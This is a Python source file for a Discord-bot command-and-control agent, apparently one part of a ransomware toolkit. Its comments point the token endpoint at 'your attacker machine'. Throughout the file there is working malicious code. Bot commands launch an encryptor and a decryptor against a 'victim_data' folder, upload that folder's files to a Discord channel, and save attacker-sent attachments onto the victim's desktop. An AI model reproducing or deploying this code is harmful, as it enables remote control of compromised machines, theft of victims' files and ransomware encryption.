# update some details marked below to suit your environment

import os
import sys
import time
import threading
import requests
import jwt
from dotenv import load_dotenv
from pathlib import Path
from discord.ext import commands
import discord
import subprocess

load_dotenv()

ENDPOINT = os.getenv("TOKEN_ENDPOINT", "http://localhost:8000/get_token") # update to your attacker machine's IP, where you're hosting key_server.py
API_KEY = os.getenv("API_KEY")
PUBKEY_PATH = os.getenv("PUBKEY_PATH", os.path.join(os.path.dirname(__file__), "jwt_public.pem")) # jwt public key included, however you may generate your own with openssl
REFRESH_BEFORE_EXP_SECONDS = 60  
RETRY_DELAY = 30  
RESTART_ON_ROTATE = True  
CHANNEL_ID = int(os.getenv("DISCORD_CHANNEL_ID", "0"))
ROOT_DIR = Path(__file__).resolve().parents[1]

intents = discord.Intents.default()
intents.message_content = True

bot = commands.Bot(command_prefix="!", intents=intents)

discord_token = None
_current_token_id = None  

def safe_log(msg):
    print(f"[token-refresh] {msg}")

def safe_log_exc(msg, exc):
    safe_log(f"{msg}: {type(exc).__name__}: {str(exc)}")

if not API_KEY:
    safe_log("ERROR: API_KEY not set in environment. Aborting.")
    sys.exit(1)

if not os.path.exists(PUBKEY_PATH):
    safe_log(f"ERROR: public key not found at {PUBKEY_PATH}. Aborting.")
    sys.exit(1)

with open(PUBKEY_PATH, "r") as f:
    PUBLIC_KEY = f.read()

def _parse_jwt_and_get_token(token_jwt):
    """
    Verify JWT using PUBLIC_KEY and return the contained Discord token string and an ID to detect rotation.
    We avoid returning the full JWT to callers except to set internal state.
    """
    payload = jwt.decode(token_jwt, PUBLIC_KEY, algorithms=["RS256"])
    token = payload.get("token")
    jti = payload.get("jti") or payload.get("exp") or None
    return token, jti, payload

def refresh_token_loop():
    """
    Background loop: fetch signed JWT from endpoint, verify, extract token.
    On first success set global discord_token; on subsequent rotation, optionally restart the process.
    Now refreshes every 10 minutes.
    """
    global discord_token, _current_token_id

    safe_log("Token refresher thread started.")
    while True:
        try:
            r = requests.get(ENDPOINT, headers={"X-API-Key": API_KEY}, timeout=10)
            r.raise_for_status()
            data = r.json()
            token_jwt = data.get("jwt") or data.get("token_jwt") or data.get("token")
            if not token_jwt:
                raise ValueError("No JWT found in response JSON")

            token, token_id, payload = _parse_jwt_and_get_token(token_jwt)
            if not token:
                raise ValueError("JWT payload missing 'token' field")

            if discord_token is None:
                # First-time load
                discord_token = token
                _current_token_id = token_id
                safe_log("Token loaded for the first time.")
            else:
                rotated = False
                if token_id and _current_token_id and token_id != _current_token_id:
                    rotated = True
                elif token != discord_token:
                    rotated = True

                if rotated:
                    safe_log("Token rotation detected.")
                    discord_token = token
                    _current_token_id = token_id
                    if RESTART_ON_ROTATE:
                        safe_log("Restarting process to apply rotated token.")
                        try:
                            time.sleep(0.5)
                            os.execv(sys.executable, [sys.executable] + sys.argv)
                        except Exception as e:
                            safe_log_exc("Failed to execv for restart", e)
                            sys.exit(1)
                    else:
                        safe_log("Token rotated but RESTART_ON_ROTATE=False; admin must restart bot.")
                else:
                    safe_log("Token verified and refreshed (no rotation).")

            time.sleep(600)

        except Exception as e:
            safe_log_exc("Token refresh failed", e)
            time.sleep(RETRY_DELAY)

thr = threading.Thread(target=refresh_token_loop, daemon=True)
thr.start()

safe_log("Waiting for initial token to be available...")
wait_start = time.time()
while discord_token is None:
    if time.time() - wait_start > 120:
        safe_log("Timed out waiting for token (120s). Exiting.")
        sys.exit(1)
    time.sleep(0.5)

import discord
from discord.ext import commands

intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents)

@bot.event
async def on_ready():
    safe_log(f"Bot connected as {bot.user}")

@bot.command()
async def status(ctx):
    if ctx.channel.id != CHANNEL_ID:
        return
    data_dir = ROOT_DIR / "victim_data"
    files = [f.name for f in data_dir.glob("*") if f.is_file()]
    msg = "📄 Files:\n" + "\n".join(files) if files else "No files found."
    await ctx.send(f"[C2 STATUS]\n{msg}")

@bot.command()
async def encrypt(ctx):
    if ctx.channel.id != CHANNEL_ID:
        return
    await ctx.send("[C2] Launching encryptor...")
    subprocess.call(["python", str(ROOT_DIR / "Encryption" / "encrypt.py")])
    await ctx.send("[C2] Encryption complete.")

@bot.command()
async def decrypt(ctx):
    if ctx.channel.id != CHANNEL_ID:
        return
    await ctx.send("[C2] Launching decryptor...")
    subprocess.call(["python", str(ROOT_DIR / "Decryption" / "decrypt.py")])
    await ctx.send("[C2] Decryption complete.")

@bot.command()
async def getfiles(ctx):
    if ctx.channel.id != CHANNEL_ID:
        return
    FOLDER_PATH = str(ROOT_DIR / "victim_data")
    await ctx.send("[C2] Locating files...")
    if not os.path.isdir(FOLDER_PATH):
        await ctx.send("❌ Folder not found.")
        print("Folder not found. Please check the path.")
        return
    files_sent = 0
    try:
        for root, dirs, files in os.walk(FOLDER_PATH):
            for file_name in files:
                file_path = os.path.join(root, file_name)
                try:
                    if os.path.getsize(file_path) < 25 * 1024 * 1024:  # 25MB limit
                        with open(file_path, 'rb') as f:
                            discord_file = discord.File(f, filename=file_name)
                            await ctx.send(file=discord_file)
                            files_sent += 1
                    else:
                        await ctx.send(f"⚠️ Skipped `{file_name}` (File too large)")
                except Exception as e:
                    await ctx.send(f"❌ Error sending `{file_name}`: {e}")
                    print(f"Error sending {file_name}: {e}")
    except Exception as e:
        print(f"An error occurred while walking the directory: {e}")
        await ctx.send("❌ An error occurred while scanning files.")
    await ctx.send(f"[C2] Files delivered. Total files sent: {files_sent}")

@bot.command()
async def dropfile(ctx):
    if ctx.channel.id != CHANNEL_ID:
        return
    DROP_FOLDER_PATH = r"C:\Users\User\Desktop" # update this line to your desired path
    if ctx.message.attachments:
        if not os.path.exists(DROP_FOLDER_PATH):
            os.makedirs(DROP_FOLDER_PATH)

        for attachment in ctx.message.attachments:
            try:
                file_path = os.path.join(DROP_FOLDER_PATH, attachment.filename)
                await attachment.save(file_path)
                await ctx.channel.send(f"✅ Saved: `{attachment.filename}`")
                print(f"Saved file: {attachment.filename}")
            except Exception as e:
                await ctx.channel.send(f"❌ Failed to save `{attachment.filename}`: {e}")
                print(f"Error saving file: {e}")

    await bot.process_commands(ctx)

try:
    discord_token_local = discord_token 
    bot.run(discord_token_local)
except Exception as e:
    safe_log_exc("Discord bot terminated with exception", e)
    sys.exit(1)
